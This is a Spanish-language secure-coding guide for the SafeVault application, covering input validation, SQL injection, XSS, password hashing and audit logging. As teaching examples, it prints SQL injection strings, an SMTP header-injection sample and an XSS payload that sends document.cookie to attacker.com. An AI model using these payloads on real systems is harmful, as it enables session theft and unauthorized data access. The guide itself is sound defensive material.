# Guía de Seguridad - SafeVault

## Documento de Prácticas Seguras

Este documento detalla todas las medidas de seguridad implementadas en la aplicación SafeVault.

## 1. Validación de Entrada (Input Validation)

### Principio
> "No confíes nunca en la entrada del usuario"

Todos los datos del usuario se validan tanto en el cliente como en el servidor.

### Implementación

#### Validación de Username
- **Requisitos:**
  - Longitud: 3-50 caracteres
  - Caracteres permitidos: [a-zA-Z0-9_-]
  - No permitidos: espacios, caracteres especiales, caracteres de control

- **Código:**
```csharp
if (!Regex.IsMatch(username, @"^[a-zA-Z0-9_-]+$"))
{
    throw new ArgumentException("Username inválido");
}
```

#### Validación de Email
- **Requisitos:**
  - Formato válido de correo electrónico
  - Máximo 100 caracteres
  - No contiene caracteres de control (inyección SMTP)

- **Detección de ataques:**
  - Inyección de headers SMTP: `user@example.com\nBcc: attacker@evil.com`
  - URLs malformadas

#### Validación de Password
- **Requisitos:**
  - Mínimo 8 caracteres, máximo 128
  - Debe contener:
    - Al menos 1 mayúscula
    - Al menos 1 minúscula
    - Al menos 1 número
    - Al menos 1 carácter especial (!@#$%^&*)

### Sanitización de Entrada

#### Para mostrar en HTML
```csharp
string sanitized = InputValidator.SanitizeForHTML(userInput);
// Convierte: < a href="test"> 
// A:        &lt; a href=&quot;test&quot;&gt;
```

#### Para SQL (capa adicional)
```csharp
string sanitized = InputValidator.SanitizeForSQL(userInput);
// Aunque las consultas parametrizadas son la defensa principal
```

## 2. Prevención de SQL Injection

### ¿Qué es SQL Injection?

Ataque donde el atacante inyecta código SQL malicioso en campos de entrada:

```sql
-- Entrada del atacante:
' UNION SELECT * FROM Users --

-- Consulta concatenada (INSEGURA):
SELECT * FROM Users WHERE Username = '' UNION SELECT * FROM Users --'

-- Resultado: Obtiene acceso no autorizado a todos los usuarios
```

### Defensa Principal: Consultas Parametrizadas

**✅ CORRECTO:**
```csharp
using (SqlCommand command = new SqlCommand(
    "SELECT * FROM Users WHERE Username = @Username", 
    connection))
{
    command.Parameters.AddWithValue("@Username", userInput);
    SqlDataReader reader = command.ExecuteReader();
}
```

**❌ INCORRECTO:**
```csharp
// NUNCA HACER ESTO
string query = $"SELECT * FROM Users WHERE Username = '{userInput}'";
SqlCommand command = new SqlCommand(query, connection);
```

### Por qué funcionan las consultas parametrizadas

1. **Separación de código y datos**: El motor SQL sabe dónde termina el código SQL y dónde comienzan los datos
2. **No interpretación de datos**: Los parámetros nunca se interpretan como código
3. **Tipado de datos**: El parámetro se valida según su tipo

### Patrones de ataque detectados

Nuestra clase `InputValidator` detecta patrones comunes de SQL Injection:

```
✓ UNION SELECT ...
✓ ' OR '1'='1
✓ '; DROP TABLE ...
✓ '; INSERT INTO ...
✓ '; UPDATE ...
✓ /* */ (comentarios)
✓ -- (comentarios)
✓ EXEC / EXECUTE
```

### Ejemplo de Detección

```csharp
string input = "admin' OR '1'='1";
bool isSQLInjection = InputValidator.DetectSQLInjectionAttempt(input);
// Resultado: true - Ataque detectado y bloqueado
```

## 3. Prevención de XSS (Cross-Site Scripting)

### ¿Qué es XSS?

Ataque donde el atacante inyecta código JavaScript/HTML malicioso que se ejecuta en el navegador:

```html
<!-- Entrada del atacante en campo de comentario: -->
<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>

<!-- Almacenado en base de datos y mostrado a todos los usuarios -->
<!-- El script se ejecuta en cada navegador que vea el comentario -->
```

### Tipos de XSS

#### 1. Stored XSS (Almacenado)
- Se almacena el código malicioso en la base de datos
- Se ejecuta cada vez que se muestra el contenido
- **Más peligroso** porque afecta a todos los usuarios

#### 2. Reflected XSS (Reflejado)
- Se pasa como parámetro en la URL
- Se muestra directamente en la página
- **Menos peligroso** porque requiere que el usuario haga clic en un enlace malicioso

#### 3. DOM-based XSS
- Se manipula el DOM del lado del cliente
- Vulnerable si se usa `innerHTML` con entrada del usuario

### Defensa: Detección

```csharp
string input = "<img src=x onerror=alert('XSS')>";
bool isXSS = InputValidator.DetectXSSAttempt(input);
// Resultado: true - Ataque detectado

// Patrones detectados:
// ✓ <script> tags
// ✓ Event handlers (onclick, onerror, onload, etc.)
// ✓ javascript: protocol
// ✓ <iframe>, <object>, <embed>
// ✓ <style> injection
```

### Defensa: Sanitización (Output Encoding)

**Antes:**
```
<script>alert('XSS')</script>
```

**Después de SanitizeForHTML:**
```
&lt;script&gt;alert('XSS')&lt;/script&gt;
```

En HTML, esto se muestra como texto plano, no se ejecuta como código:
```
<script>alert('XSS')</script>
```

### Implementación

```csharp
string userComment = request.GetParameter("comment");

// 1. Detectar intento
if (InputValidator.DetectXSSAttempt(userComment))
{
    LogSecurityEvent("XSS_ATTEMPT", userComment);
    return BadRequest("Entrada contiene caracteres no permitidos");
}

// 2. Sanitizar
string safeComment = InputValidator.SanitizeForHTML(userComment);

// 3. Almacenar y mostrar
database.SaveComment(safeComment);
```

## 4. Hashing Seguro de Contraseñas

### ¿Por qué NO guardar contraseñas en texto plano?

Si la base de datos se ve comprometida, todos los usuarios están en riesgo.

### Algoritmo: PBKDF2 (Password-Based Key Derivation Function 2)

Características:
- **Iteraciones múltiples**: 10,000 iteraciones hacen que sea lento de calcular
- **Salt único**: Cada contraseña tiene un salt diferente
- **SHA256**: Algoritmo criptográfico fuerte

### Proceso de Registro

```
1. Usuario ingresa: "MySecurePassword123!@#"
2. Generar salt aleatorio de 16 bytes
3. Aplicar PBKDF2(password, salt, 10000 iteraciones)
4. Guardar en BD: hash (base64) y salt (base64)
5. Descartar la contraseña en texto plano
```

### Proceso de Autenticación

```
1. Usuario ingresa: "MySecurePassword123!@#"
2. Obtener hash y salt de la BD
3. Aplicar PBKDF2(password ingresado, salt de BD, 10000)
4. Comparar hash calculado con hash en BD
5. Si coinciden: usuario autenticado
```

### Código

```csharp
// Registro
string salt = DatabaseManager.GenerateSalt();
byte[] saltBytes = Encoding.UTF8.GetBytes(salt);
string hashedPassword = DatabaseManager.HashPassword(password, saltBytes);
db.SaveUser(username, email, hashedPassword, salt);

// Autenticación
var user = db.GetUser(username);
byte[] saltBytes = Encoding.UTF8.GetBytes(user.PasswordSalt);
string incomingHash = DatabaseManager.HashPassword(incomingPassword, saltBytes);
bool isValidPassword = (incomingHash == user.PasswordHash);
```

## 5. Auditoría y Logging

### Eventos Registrados

#### LoginAttempts Table
```sql
CREATE TABLE LoginAttempts (
    AttemptID INT PRIMARY KEY AUTO_INCREMENT,
    UserID INT,
    AttemptDate DATETIME,
    IsSuccessful BIT,
    IPAddress VARCHAR(45),
    UserAgent VARCHAR(500)
);
```

**Casos de uso:**
- Detectar múltiples intentos fallidos (posible ataque de fuerza bruta)
- Rastrear accesos anómalos por ubicación geográfica
- Identificar patrones de comportamiento sospechoso

#### AuditLog Table
```sql
CREATE TABLE AuditLog (
    LogID INT PRIMARY KEY AUTO_INCREMENT,
    UserID INT,
    Action VARCHAR(100),
    TableName VARCHAR(100),
    ChangedData JSON,
    ChangeDate DATETIME
);
```

**Casos de uso:**
- Rastrear cambios de datos sensibles
- Cumplimiento normativo (GDPR, etc.)
- Investigación de incidentes de seguridad

## 6. Defensa en Profundidad

### Múltiples Capas de Protección

```
┌─────────────────────────────────────────────────────┐
│ 1. Validación en Cliente (JavaScript)              │ ← Experiencia UX
├─────────────────────────────────────────────────────┤
│ 2. Validación en Servidor (InputValidator.cs)      │ ← Primera línea
├─────────────────────────────────────────────────────┤
│ 3. Detección de Patrones (Regex)                   │ ← Segunda línea
├─────────────────────────────────────────────────────┤
│ 4. Sanitización (SanitizeForHTML/SQL)             │ ← Tercera línea
├─────────────────────────────────────────────────────┤
│ 5. Consultas Parametrizadas (SQL)                 │ ← Cuarta línea
├─────────────────────────────────────────────────────┤
│ 6. Control de Acceso a BD (Permisos)              │ ← Quinta línea
├─────────────────────────────────────────────────────┤
│ 7. Auditoría y Logging                            │ ← Detección
└─────────────────────────────────────────────────────┘
```

### Ventajas de la Defensa en Profundidad

- **Una capa falla**: Las otras aún protegen
- **Diferentes tipos de ataques**: Cada capa detiene tipos diferentes
- **Múltiples vectores de ataque**: Complicado para el atacante
- **Cumplimiento normativo**: Demuestra diligencia debida

## 7. Principios de Seguridad Implementados

### Principio del Menor Privilegio
```sql
-- Usuario de aplicación con permisos limitados
CREATE USER app_user WITH PASSWORD 'secure_password';
GRANT SELECT, INSERT, UPDATE ON dbo.Users TO app_user;
-- NO se da permiso para DROP, ALTER, CREATE
```

### Fail Secure (Seguro por defecto)
```csharp
// Si algo falla, denegar acceso
public bool IsUserAuthorized(string username)
{
    try
    {
        var user = GetUser(username);
        return user != null && user.IsActive;
    }
    catch (Exception ex)
    {
        logger.LogError($"Authorization check failed: {ex}");
        return false; // ← Deny on error
    }
}
```

### Defense in Breadth
- No reliar en una única técnica de seguridad
- Implementar múltiples controles

### Know Your Enemy
- Entender cómo funcionan los ataques
- Probar la aplicación con ataques reales
- Mantener actualizado sobre nuevas vulnerabilidades

## 8. Checklist de Seguridad

Antes de ir a producción, verificar:

- [ ] Todas las entradas validadas en servidor
- [ ] Consultas parametrizadas para todas las bases de datos
- [ ] HTTPS/TLS habilitado
- [ ] Contraseñas hasheadas con salt
- [ ] Auditoría y logging implementados
- [ ] Rate limiting contra fuerza bruta
- [ ] CSRF tokens implementados
- [ ] Headers de seguridad configurados
- [ ] Dependencias actualizadas
- [ ] Pruebas de penetración realizadas
- [ ] Política de contraseña fuerte
- [ ] 2FA disponible para usuarios

## 9. Referencias y Recursos

- [OWASP Top 10 2021](https://owasp.org/Top10/)
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)
- [Microsoft Security Best Practices](https://docs.microsoft.com/en-us/security/)
- [CWE/SANS Top 25](https://cwe.mitre.org/top25/)

---

**Documento versión**: 1.0
**Última actualización**: Enero 2026
